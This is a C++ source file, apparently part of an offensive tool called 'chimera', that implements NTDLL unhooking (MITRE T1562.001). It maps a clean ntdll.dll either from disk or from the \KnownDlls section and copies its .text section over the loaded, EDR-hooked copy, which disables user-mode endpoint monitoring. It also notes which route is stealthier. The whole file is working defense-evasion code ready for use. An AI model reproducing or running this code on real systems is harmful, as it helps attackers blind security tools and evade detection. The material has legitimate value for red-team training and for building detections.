// NTDLL Unhooking — MITRE T1562.001
//
// EDRs inject a DLL into every process and patch the first bytes of sensitive
// ntdll.dll functions with JMP instructions that redirect to EDR analysis code.
// Restoring the original bytes from a clean copy of ntdll bypasses these hooks.
//
// Two sources implemented:
//   "disk"       — Read C:\Windows\System32\ntdll.dll from disk. Classic, reliable.
//   "knowndlls"  — Map \KnownDlls\ntdll.dll from KnownDlls section. Stealthier —
//                  no file handle to C:\Windows\System32 (often monitored).
//
// The tool copies the .text section from the clean image over the hooked .text
// section in the currently loaded ntdll. All subsequent ntdll calls bypass
// user-mode EDR hooks.
//
// Reference: RTO CRTO course materials, MDSec research on unhooking

#include "common.h"
#include <cstring>
#include <string>

static bool unhook_from_memory(LPVOID clean_image, SIZE_T clean_size, const char* target_dll) {
    HMODULE hTarget = GetModuleHandleA(target_dll);
    if (!hTarget) {
        ch_err("Target module %s not loaded", target_dll);
        return false;
    }
    ch_info("Target in memory: %s @ %p", target_dll, hTarget);
    ch_info("Clean source    : %p (%zu bytes)", clean_image, clean_size);

    PIMAGE_SECTION_HEADER clean_text = ch_find_section(clean_image, ".text");
    if (!clean_text) { ch_err("Could not find .text section in clean image"); return false; }

    LPVOID hooked_text = reinterpret_cast<BYTE*>(hTarget) + clean_text->VirtualAddress;
    LPVOID source_text = reinterpret_cast<BYTE*>(clean_image) + clean_text->VirtualAddress;
    DWORD  text_size   = clean_text->Misc.VirtualSize;

    ch_info(".text section: VA=%p size=0x%lX", hooked_text, (unsigned long)text_size);

    // Sample pre/post bytes of a commonly hooked function
    FARPROC pNtAllocate = GetProcAddress(hTarget, "NtAllocateVirtualMemory");
    if (pNtAllocate) ch_hex(pNtAllocate, 16, "NtAllocateVirtualMemory before");

    DWORD old_protect = 0;
    if (!VirtualProtect(hooked_text, text_size, PAGE_EXECUTE_READWRITE, &old_protect)) {
        ch_err("VirtualProtect failed: 0x%lX", GetLastError());
        return false;
    }

    std::memcpy(hooked_text, source_text, text_size);

    DWORD dummy = 0;
    VirtualProtect(hooked_text, text_size, old_protect, &dummy);
    FlushInstructionCache(GetCurrentProcess(), hooked_text, text_size);

    if (pNtAllocate) ch_hex(pNtAllocate, 16, "NtAllocateVirtualMemory  after");

    return true;
}

static int unhook_from_disk(const char* target_dll) {
    std::wstring path = L"C:\\Windows\\System32\\";
    std::string  t(target_dll);
    path.append(t.begin(), t.end());

    ch_info("Reading fresh copy from: %ls", path.c_str());

    HANDLE hFile = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ,
                               nullptr, OPEN_EXISTING, 0, nullptr);
    if (hFile == INVALID_HANDLE_VALUE) {
        ch_err("CreateFile failed: 0x%lX", GetLastError());
        return 1;
    }

    HANDLE hMap = CreateFileMappingA(hFile, nullptr, PAGE_READONLY | SEC_IMAGE, 0, 0, nullptr);
    if (!hMap) { CloseHandle(hFile); ch_err("CreateFileMapping failed"); return 1; }

    LPVOID pMapped = MapViewOfFile(hMap, FILE_MAP_READ, 0, 0, 0);
    if (!pMapped) { CloseHandle(hMap); CloseHandle(hFile); ch_err("MapViewOfFile failed"); return 1; }

    MEMORY_BASIC_INFORMATION mbi = {};
    VirtualQuery(pMapped, &mbi, sizeof(mbi));

    bool ok = unhook_from_memory(pMapped, mbi.RegionSize, target_dll);

    UnmapViewOfFile(pMapped);
    CloseHandle(hMap);
    CloseHandle(hFile);

    if (ok) {
        ch_ok("Unhooked %s using disk source.", target_dll);
        return 0;
    }
    return 1;
}

static int unhook_from_knowndlls(const char* target_dll) {
    // KnownDlls are pre-mapped by Session Manager — accessing them doesn't
    // require reading from disk (quieter for file-monitoring EDR).
    ch_info("Opening \\KnownDlls\\%s section...", target_dll);

    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    auto NtOpenSection = reinterpret_cast<NTSTATUS(NTAPI*)(PHANDLE, ACCESS_MASK, POBJECT_ATTRIBUTES)>(
        GetProcAddress(hNtdll, "NtOpenSection"));
    auto RtlInitUnicodeString = reinterpret_cast<VOID(NTAPI*)(PUNICODE_STRING, PCWSTR)>(
        GetProcAddress(hNtdll, "RtlInitUnicodeString"));
    if (!NtOpenSection || !RtlInitUnicodeString) { ch_err("NT resolve failed"); return 1; }

    std::wstring section = L"\\KnownDlls\\";
    std::string s(target_dll);
    section.append(s.begin(), s.end());

    UNICODE_STRING us;
    RtlInitUnicodeString(&us, section.c_str());

    OBJECT_ATTRIBUTES oa = {};
    oa.Length = sizeof(oa);
    oa.ObjectName = &us;
    oa.Attributes = OBJ_CASE_INSENSITIVE;

    HANDLE hSection = nullptr;
    NTSTATUS status = NtOpenSection(&hSection, SECTION_MAP_READ | SECTION_QUERY, &oa);
    if (status != STATUS_SUCCESS) {
        ch_err("NtOpenSection failed: 0x%lX", (unsigned long)status);
        return 1;
    }

    LPVOID pMapped = MapViewOfFile(hSection, FILE_MAP_READ, 0, 0, 0);
    if (!pMapped) { CloseHandle(hSection); ch_err("MapViewOfFile failed"); return 1; }

    MEMORY_BASIC_INFORMATION mbi = {};
    VirtualQuery(pMapped, &mbi, sizeof(mbi));

    bool ok = unhook_from_memory(pMapped, mbi.RegionSize, target_dll);

    UnmapViewOfFile(pMapped);
    CloseHandle(hSection);

    if (ok) {
        ch_ok("Unhooked %s using KnownDlls source.", target_dll);
        return 0;
    }
    return 1;
}

int cmd_unhook(int argc, char** argv) {
    const char* source = "disk";
    const char* target = "ntdll.dll";

    for (int i = 1; i < argc; ++i) {
        if (std::strcmp(argv[i], "--source") == 0 && i + 1 < argc) source = argv[++i];
        else if (std::strcmp(argv[i], "--target") == 0 && i + 1 < argc) target = argv[++i];
        else if (std::strcmp(argv[i], "--help") == 0) {
            printf("Usage: chimera unhook [--source disk|knowndlls] [--target <dll_name>]\n");
            printf("  --source disk       read fresh copy from C:\\Windows\\System32\\ (default)\n");
            printf("  --source knowndlls  map from \\KnownDlls\\ section (stealthier)\n");
            printf("  --target <dll>      module to unhook (default: ntdll.dll)\n");
            return 0;
        }
    }

    ch_info("Unhook operation — source: %s, target: %s", source, target);

    if (std::strcmp(source, "disk") == 0)       return unhook_from_disk(target);
    if (std::strcmp(source, "knowndlls") == 0)  return unhook_from_knowndlls(target);

    ch_err("Unknown source: %s", source);
    return 1;
}
